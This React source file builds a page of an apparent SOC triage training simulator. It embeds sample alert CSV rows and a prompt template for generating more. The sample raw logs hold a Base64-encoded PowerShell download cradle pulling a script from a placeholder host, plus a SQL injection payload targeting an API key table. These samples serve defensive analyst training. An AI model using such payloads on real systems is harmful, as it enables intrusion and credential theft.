import { useState } from "react";
import { useNavigate } from "react-router-dom";
import { Check, Copy, Download, FileUp, PlusCircle, Sparkles } from "lucide-react";
import { api } from "../api/client";
import type { AlertImportResult, Severity } from "../types/soc";

const SAMPLE_CSV_CONTENT = `timestamp,source_ip,destination_ip,username,event_type,severity,description,is_false_positive,asset,location,detection_tool,raw_log,mitre_id,mitre_tactic,rationale,campaign_id,campaign_name,campaign_stage
2025-09-01 09:10,198.51.100.42,10.10.0.50,jordan.lee,Phishing Email,High,"Inbound billing notice triggered external domain alignment rule",false,fin-lt-11,Chicago,EmailGateway,"[2025-09-01 09:10] EmailGateway to=jordan.lee from=ap@acme-corp.com return_path=bounce@pay-verify-docs.example spf=fail dkim=none dmarc=fail url=hxxps://pay-verify-docs.example/login",T1566.002,Initial Access,"Stage 1: Spoofed invoice email failed SPF/DKIM/DMARC with mismatched Return-Path domain (pay-verify-docs.example).",CAMP-03,Invoice Redirect,1
2025-09-01 09:16,198.51.100.42,10.0.4.18,jordan.lee,Malicious Script Execution,High,"Encoded PowerShell command invoked by Office child process",false,fin-lt-11,Chicago,Sysmon,"[2025-09-01 09:16] Sysmon EventID=1 parent=winword.exe cmd=powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8AcABhAHkALQB2AGUAcgBpAGYAeQAtAGQAbwBjAHMALgBlAHgAYQBtAHAAbABlAC8AcwAyAC4AcABzADEAIgApAA== user=jordan.lee host=fin-lt-11",T1059.001,Execution,"Stage 2: Decoded UTF-16LE PowerShell downloads s2.ps1 from pay-verify-docs.example shortly after the spoofed email.",CAMP-03,Invoice Redirect,2
2025-09-01 10:05,10.0.4.22,10.0.2.15,it-scanner,Port Scan,Low,"Sequential TCP service sweep detected across internal server",true,app-srv-04,London,IDS,"[2025-09-01 10:05] IDS tcp_enum src=10.0.4.22 dst=10.0.2.15 host=app-srv-04 ref=CHG-2025-204",T1046,Discovery,"Authorized internal Nessus scanner (10.0.4.22) operating within approved change window CHG-2025-204.",,,"0"
2025-09-01 10:42,203.0.113.67,10.10.2.20,,Exploit Attempt,Critical,"WAF triggered SQL syntax rule on customer billing API",false,billing-api-02,Virginia,WAF,"[2025-09-01 10:42] WAF POST /api/orders?id=1' UNION SELECT null,api_key FROM creds-- status=403 src=203.0.113.67 host=billing-api-02",T1190,Initial Access,"Targeted SQL injection attempt against production billing API; escalate to confirm no bypass requests succeeded.",,,"0"
`;

const AI_PROMPT_TEMPLATE = `Act as a Senior SOC Lead & Purple Team Engineer. Generate an enterprise-grade SOC Level 1 triage training pack for SOC-L1 SimLab v3.0 as a valid RFC-4180 CSV containing 26 realistic security alerts:
- 20 True Positives (is_false_positive=false)
- 6 subtle False Positives (is_false_positive=true)
- Include at least ONE linked multi-stage campaign (3–5 connected rows sharing the same campaign_id like CAMP-03, campaign_name, and sequential campaign_stage 1, 2, 3...)
- Shuffle standalone alerts naturally—do NOT group all false positives together.

Use this exact 18-column header row:
timestamp,source_ip,destination_ip,username,event_type,severity,description,is_false_positive,asset,location,detection_tool,raw_log,mitre_id,mitre_tactic,rationale,campaign_id,campaign_name,campaign_stage

Scenario Design Requirements:
1. True Positives (20 alerts): Cover diverse kill-chain stages—phishing with mismatched Return-Path/SPF failures, brute-force followed by success, impossible-travel VPN logins, encoded PowerShell download cradles, LSASS credential dumping, web shells, lateral RDP/WinRM/SMB movement, DNS TXT tunneling, exposed cloud IAM keys, SQLi/CVE exploits, and ransomware file renames. Mix severities (Critical, High, Medium, Low).
2. Subtle False Positives (6 alerts): Look suspicious at first glance and require checking raw_log/context—e.g.:
   - Authorized internal scanner (10.0.4.22) referencing an approved change ticket (CHG-2025-xxx)
   - Encoded PowerShell deployment script executed by a CI/CD service account (svc-deploy)
   - Developer compiling a local binary inside ./target/debug/ under cargo
   - 2–3 MFA failures from the user's known corporate workstation before succeeding
   - Authenticated vendor newsletter (spf=pass dkim=pass dmarc=pass) tripped by a keyword rule
   - Authorized scheduled backup transfer matching an approved maintenance window
3. Decoder-Ready Artifacts:
   - For encoded PowerShell alerts, include a valid Base64 string after \`-EncodedCommand \` inside raw_log (UTF-16LE or UTF-8) that decodes cleanly in our Artifact Decoder tab.
   - For phishing alerts, use event_type="Phishing Email" and include realistic from/return_path/spf/dkim/dmarc tokens in raw_log.
   - Use RFC 5737 TEST-NET ranges (198.51.100.x, 203.0.113.x, 192.0.2.x) for external attacker IPs and RFC1918 (10.x.x.x, 172.16.x.x, 192.168.x.x) for internal hosts.
4. Strict Anti-Spoiler Rule: NEVER mention "false positive", "benign", "legitimate", "true positive", "malicious", "normal user error", "maintenance window", or "attack" in description or raw_log. Keep descriptions strictly neutral SIEM summaries. Put the verdict and reasoning ONLY inside rationale.
5. Allowed event_type values (so SOP playbooks match): Brute-force, Malware Detected, Phishing Email, Suspicious Login, Data Exfiltration Attempt, Privilege Escalation, Ransomware Activity, Suspicious DNS Query, Unauthorized Access, Port Scan, Web Shell Detected, Malicious Script Execution, Failed MFA Attempt, Suspicious Process, Exploit Attempt, Credential Dumping Attempt.

Formatting Rules:
- Output ONLY raw CSV text (no markdown code fences, no intro or summary).
- Wrap fields containing commas in double quotes and escape internal double quotes as "".
- timestamp format: YYYY-MM-DD HH:MM (spanning one 8-hour shift).
- severity must be one of: Critical, High, Medium, Low.
- is_false_positive must be lowercase true or false.
- Leave campaign_id and campaign_name empty and set campaign_stage to 0 for standalone alerts.`;

const EVENT_TYPES = [
  "Brute-force",
  "Malware Detected",
  "Phishing Email",
  "Suspicious Login",
  "Data Exfiltration Attempt",
  "Privilege Escalation",
  "Ransomware Activity",
  "Suspicious DNS Query",
  "Unauthorized Access",
  "Port Scan",
  "Web Shell Detected",
  "Malicious Script Execution",
  "Failed MFA Attempt",
  "Suspicious Process",
  "Exploit Attempt",
  "Credential Dumping Attempt",
];

export function ScenariosPage() {
  const navigate = useNavigate();
  const [copiedPrompt, setCopiedPrompt] = useState(false);

  // CSV Import state
  const [file, setFile] = useState<File | null>(null);
  const [importing, setImporting] = useState(false);
  const [importResult, setImportResult] = useState<AlertImportResult | null>(null);
  const [importError, setImportError] = useState<string | null>(null);

  // Single alert builder state
  const [eventType, setEventType] = useState("Suspicious Login");
  const [severity, setSeverity] = useState<Severity>("High");
  const [sourceIp, setSourceIp] = useState("");
  const [destinationIp, setDestinationIp] = useState("");
  const [username, setUsername] = useState("");
  const [asset, setAsset] = useState("");
  const [location, setLocation] = useState("");
  const [detectionTool, setDetectionTool] = useState("SIEM");
  const [mitreId, setMitreId] = useState("");
  const [mitreTactic, setMitreTactic] = useState("");
  const [description, setDescription] = useState("");
  const [rawLog, setRawLog] = useState("");
  const [rationale, setRationale] = useState("");
  const [isFalsePositive, setIsFalsePositive] = useState(false);
  const [creating, setCreating] = useState(false);
  const [createSuccess, setCreateSuccess] = useState<string | null>(null);
  const [createError, setCreateError] = useState<string | null>(null);

  const handleCopyPrompt = async () => {
    await navigator.clipboard.writeText(AI_PROMPT_TEMPLATE);
    setCopiedPrompt(true);
    setTimeout(() => setCopiedPrompt(false), 2000);
  };

  const handleDownloadSampleCsv = () => {
    const blob = new Blob([SAMPLE_CSV_CONTENT], { type: "text/csv;charset=utf-8;" });
    const url = URL.createObjectURL(blob);
    const link = document.createElement("a");
    link.href = url;
    link.download = "simlab_v3_sample_alerts.csv";
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
    URL.revokeObjectURL(url);
  };

  const handleCsvUpload = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!file) {
      setImportError("Select a CSV file first.");
      return;
    }
    setImporting(true);
    setImportError(null);
    setImportResult(null);
    try {
      const res = await api.importAlertsCsv(file);
      setImportResult(res);
      window.dispatchEvent(new Event("soc-shift-updated"));
    } catch (err) {
      setImportError(err instanceof Error ? err.message : "CSV import failed");
    } finally {
      setImporting(false);
    }
  };

  const handleCreateSingle = async (e: React.FormEvent) => {
    e.preventDefault();
    setCreating(true);
    setCreateError(null);
    setCreateSuccess(null);
    try {
      const created = await api.createAlert({
        source_ip: sourceIp.trim() || "0.0.0.0",
        destination_ip: destinationIp.trim(),
        username: username.trim(),
        event_type: eventType,
        severity,
        description: description.trim(),
        is_false_positive: isFalsePositive,
        asset: asset.trim(),
        location: location.trim(),
        detection_tool: detectionTool.trim() || "SIEM",
        raw_log: rawLog.trim(),
        mitre_id: mitreId.trim(),
        mitre_tactic: mitreTactic.trim(),
        rationale: rationale.trim(),
      });
      setCreateSuccess(`Added Incident #${created.id} (${created.event_type}) to the War Room.`);
      setDescription("");
      setRawLog("");
      setRationale("");
      window.dispatchEvent(new Event("soc-shift-updated"));
    } catch (err) {
      setCreateError(err instanceof Error ? err.message : "Failed to create alert");
    } finally {
      setCreating(false);
    }
  };

  return (
    <div>
      <div className="page-header">
        <div>
          <h1 className="page-title">Scenario Studio</h1>
          <p className="page-subtitle">
            Generate AI-authored training packs, bulk-import CSV alerts, or craft custom incidents.
          </p>
        </div>
      </div>

      <div className="inv-layout" style={{ marginBottom: "1.25rem" }}>
        <section className="panel">
          <div
            style={{
              display: "flex",
              justifyContent: "space-between",
              alignItems: "center",
              gap: "0.75rem",
              marginBottom: "0.75rem",
            }}
          >
            <div style={{ display: "flex", alignItems: "center", gap: "0.5rem" }}>
              <Sparkles size={16} color="var(--text-secondary)" />
              <h3 style={{ margin: 0, fontSize: "0.95rem", fontWeight: 600 }}>AI Prompt Template (v3.0)</h3>
            </div>
            <div style={{ display: "flex", gap: "0.45rem", flexWrap: "wrap" }}>
              <button type="button" className="btn btn-secondary btn-sm" onClick={handleDownloadSampleCsv}>
                <Download size={14} /> Sample CSV
              </button>
              <button type="button" className="btn btn-cyan btn-sm" onClick={handleCopyPrompt}>
                {copiedPrompt ? <Check size={14} /> : <Copy size={14} />}
                {copiedPrompt ? "Copied!" : "Copy AI Prompt"}
              </button>
            </div>
          </div>
          <p style={{ color: "var(--text-secondary)", fontSize: "0.88rem", marginTop: 0 }}>
            Paste this prompt into any AI assistant, save the output as a <code>.csv</code> file, and
            upload it on the right. The importer automatically normalizes header casing, common aliases
            (<code>src_ip</code>, <code>dst_ip</code>, <code>user</code>, <code>host</code>,{" "}
            <code>log</code>, <code>fp</code>), and mixed booleans.
          </p>
          <div className="terminal-block" style={{ fontSize: "0.78rem" }}>
            {AI_PROMPT_TEMPLATE}
          </div>
        </section>

        <section className="panel">
          <div style={{ display: "flex", alignItems: "center", gap: "0.5rem", marginBottom: "0.75rem" }}>
            <FileUp size={16} color="var(--text-secondary)" />
            <h3 style={{ margin: 0, fontSize: "0.95rem", fontWeight: 600 }}>Import Alerts from CSV</h3>
          </div>
          <form onSubmit={handleCsvUpload} style={{ display: "flex", flexDirection: "column", gap: "0.85rem" }}>
            <div className="field">
              <label htmlFor="csv-upload">Select CSV File</label>
              <input
                id="csv-upload"
                type="file"
                accept=".csv,text/csv"
                className="input"
                onChange={(e) => setFile(e.target.files?.[0] ?? null)}
              />
            </div>

            <button type="submit" className="btn btn-primary" disabled={importing}>
              <FileUp size={15} />
              {importing ? "Importing Alerts..." : "Upload & Import CSV"}
            </button>

            {importError && (
              <div style={{ color: "var(--sev-critical)", fontSize: "0.86rem" }}>{importError}</div>
            )}

            {importResult && (
              <div className="feedback-banner correct">
                <strong>Imported {importResult.imported_count} alert(s)</strong>
                {importResult.skipped_count > 0 && (
                  <span> ({importResult.skipped_count} row(s) skipped)</span>
                )}
                {importResult.warnings.length > 0 && (
                  <ul style={{ margin: "0.5rem 0 0", paddingLeft: "1.2rem", fontSize: "0.82rem" }}>
                    {importResult.warnings.map((w) => (
                      <li key={w}>{w}</li>
                    ))}
                  </ul>
                )}
                <div style={{ marginTop: "0.75rem" }}>
                  <button type="button" className="btn btn-cyan" onClick={() => navigate("/")}>
                    Open War Room Queue
                  </button>
                </div>
              </div>
            )}
          </form>
        </section>
      </div>

      <section className="panel">
        <div style={{ display: "flex", alignItems: "center", gap: "0.5rem", marginBottom: "0.9rem" }}>
          <PlusCircle size={16} color="var(--text-secondary)" />
          <h3 style={{ margin: 0, fontSize: "0.95rem", fontWeight: 600 }}>Create Single Scenario</h3>
        </div>

        <form onSubmit={handleCreateSingle} style={{ display: "flex", flexDirection: "column", gap: "0.95rem" }}>
          <div className="form-grid">
            <div className="field">
              <label htmlFor="c-type">Event Type</label>
              <select
                id="c-type"
                className="select"
                value={eventType}
                onChange={(e) => setEventType(e.target.value)}
              >
                {EVENT_TYPES.map((t) => (
                  <option key={t} value={t}>
                    {t}
                  </option>
                ))}
              </select>
            </div>

            <div className="field">
              <label htmlFor="c-sev">Severity</label>
              <select
                id="c-sev"
                className="select"
                value={severity}
                onChange={(e) => setSeverity(e.target.value as Severity)}
              >
                <option value="Critical">Critical</option>
                <option value="High">High</option>
                <option value="Medium">Medium</option>
                <option value="Low">Low</option>
              </select>
            </div>

            <div className="field">
              <label htmlFor="c-src">Source IP</label>
              <input
                id="c-src"
                className="input"
                placeholder="e.g. 203.0.113.42"
                value={sourceIp}
                onChange={(e) => setSourceIp(e.target.value)}
              />
            </div>

            <div className="field">
              <label htmlFor="c-dst">Destination IP</label>
              <input
                id="c-dst"
                className="input"
                placeholder="e.g. 10.0.10.25"
                value={destinationIp}
                onChange={(e) => setDestinationIp(e.target.value)}
              />
            </div>

            <div className="field">
              <label htmlFor="c-user">Username</label>
              <input
                id="c-user"
                className="input"
                placeholder="e.g. jdoe"
                value={username}
                onChange={(e) => setUsername(e.target.value)}
              />
            </div>

            <div className="field">
              <label htmlFor="c-asset">Asset / Host</label>
              <input
                id="c-asset"
                className="input"
                placeholder="e.g. fin-app-01"
                value={asset}
                onChange={(e) => setAsset(e.target.value)}
              />
            </div>

            <div className="field">
              <label htmlFor="c-loc">Location</label>
              <input
                id="c-loc"
                className="input"
                placeholder="e.g. London"
                value={location}
                onChange={(e) => setLocation(e.target.value)}
              />
            </div>

            <div className="field">
              <label htmlFor="c-tool">Detection Tool</label>
              <input
                id="c-tool"
                className="input"
                placeholder="e.g. EDR, IDS, SIEM"
                value={detectionTool}
                onChange={(e) => setDetectionTool(e.target.value)}
              />
            </div>

            <div className="field">
              <label htmlFor="c-mitre">MITRE Technique ID</label>
              <input
                id="c-mitre"
                className="input"
                placeholder="e.g. T1078"
                value={mitreId}
                onChange={(e) => setMitreId(e.target.value)}
              />
            </div>

            <div className="field">
              <label htmlFor="c-tactic">MITRE Tactic</label>
              <input
                id="c-tactic"
                className="input"
                placeholder="e.g. Initial Access"
                value={mitreTactic}
                onChange={(e) => setMitreTactic(e.target.value)}
              />
            </div>
          </div>

          <div className="field">
            <label htmlFor="c-desc">Description (required)</label>
            <input
              id="c-desc"
              className="input"
              required
              minLength={5}
              placeholder="Ambiguous analyst-facing summary without answer spoilers..."
              value={description}
              onChange={(e) => setDescription(e.target.value)}
            />
          </div>

          <div className="field">
            <label htmlFor="c-raw">Raw Log / Event Telemetry</label>
            <textarea
              id="c-raw"
              className="textarea"
              rows={3}
              placeholder="[2026-11-27 14:00] ..."
              value={rawLog}
              onChange={(e) => setRawLog(e.target.value)}
            />
          </div>

          <div className="field">
            <label htmlFor="c-rat">Post-Triage Debrief Rationale (hidden until submitted)</label>
            <input
              id="c-rat"
              className="input"
              placeholder="Explain why this scenario is a true positive or false positive..."
              value={rationale}
              onChange={(e) => setRationale(e.target.value)}
            />
          </div>

          <label style={{ display: "flex", alignItems: "center", gap: "0.5rem", fontSize: "0.9rem" }}>
            <input
              type="checkbox"
              checked={isFalsePositive}
              onChange={(e) => setIsFalsePositive(e.target.checked)}
            />
            Mark scenario ground truth as False Positive
          </label>

          {createError && (
            <div style={{ color: "var(--sev-critical)", fontSize: "0.86rem" }}>{createError}</div>
          )}
          {createSuccess && (
            <div className="feedback-banner correct">{createSuccess}</div>
          )}

          <div>
            <button type="submit" className="btn btn-cyan" disabled={creating}>
              <PlusCircle size={15} />
              {creating ? "Creating..." : "Add Scenario to Queue"}
            </button>
          </div>
        </form>
      </section>
    </div>
  );
}
